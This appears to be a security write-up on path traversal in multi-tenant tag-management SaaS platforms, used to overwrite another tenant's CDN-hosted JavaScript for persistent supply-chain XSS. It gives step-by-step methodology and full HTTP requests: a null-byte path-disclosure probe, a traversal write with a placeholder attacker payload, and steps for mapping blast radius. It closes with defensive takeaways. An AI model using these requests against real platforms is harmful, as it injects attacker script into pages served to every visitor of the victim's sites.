# SaaS Multi-Tenant Path Traversal to CDN File Overwrite (Supply Chain XSS)

## Overview

Tag management/SaaS platforms store per-tenant files on shared CDN tree. API endpoint writing files uses user-supplied param (revision ID, template/profile name) as unsanitized path → auth attacker on tenant A traverses out → overwrites tenant B's files.

Overwritten file = JS asset loaded by every page of victim's properties → persistent XSS across all pages.

Severity: **P1** — every property loading victim's JS affected.

---

## Indicators of Vulnerability

- SaaS platform allowing tenants to publish JS to shared CDN
- API endpoint with user-controlled param as path component for writes (`revision`, `template`, `profile`, `filename`)
- Errors revealing absolute server-side path → unsanitized path construction
- Multi-tenant sharing same FS / CDN origin path prefix
- Null-byte (`%00`) acceptance

---

## Exploitation Methodology

### Step 1 — Enumerate dir structure via error disclosure

Send malformed request forcing absolute-path error. Null byte (`profile=main%00`) common trigger.

Reveals path template:
```
/data/<platform>/accounts/<your-account>/templates/<profile>/<revision>/bundle.js
```

### Step 2 — Identify victim tenant's directory

Same template with victim account ID:
```
/data/<platform>/accounts/<victim-account>/templates/<profile>/<revision>/bundle.js
```

Account ID often discoverable from public CDN URLs (`cdn.target.example.com/utag/<account>/main/prod/bundle.js`).

### Step 3 — Craft traversal payload

```
revision=<legitimate-revision>/../../../../<victim-account>/templates/main
```

### Step 4 — Write malicious file

POST with traversal as path + JS payload as body. Platform writes to victim's CDN path.

---

## Example Requests and Responses

**Path disclosure:**
```http
POST /urest/legacy/saveTemplate?utk=<session-token> HTTP/1.1
Host: cms.target.example.com
Content-Type: application/x-www-form-urlencoded

account=attacker-account&profile=main%00&type=profile&template=profile.loader&code=// probe
```

```
Error writing file: /data/platform/accounts/attacker-account/templates/main/current/bundle.js
```

**Traversal write:**
```http
POST /urest/legacy/saveTemplate?utk=<session-token> HTTP/1.1
Host: cms.target.example.com
Content-Type: application/x-www-form-urlencoded

account=attacker-account&profile=main&type=revision&template=revision.loader
&code=/* attacker JS payload */
&revision=20240101120000/../../../../victim-account/templates/main
```

HTTP 200 → platform writes to:
```
/data/platform/accounts/victim-account/templates/main/current/bundle.js
```

Served at:
```
https://cdn.target.example.com/scripts/victim-account/main/prod/bundle.js
```

---

## Validation

1. Fetch victim CDN URL post-write, verify body contains payload
2. Load victim's page, observe script in console (`console.log('traversal-poc')`)
3. Map blast radius — identify all domains/properties loading script

---

## Key Takeaways

- **Tenant isolation must be server-side.** User params as path components must validate to prevent traversal. Allowlist alphanumeric revision IDs only.
- **Errors = recon asset.** Absolute path errors reveal dir structure. Suppress detailed errors in production.
- **Null bytes as diagnostic probe.** Null byte triggering FS error = value passed directly to file op = unsafe path construction.
- **CDN-hosted JS = high-value target.** Single write to shared CDN affects every page of every property.
- **Supply chain blind spot.** Exploitation through trusted third-party → victim org may not detect via own logs.
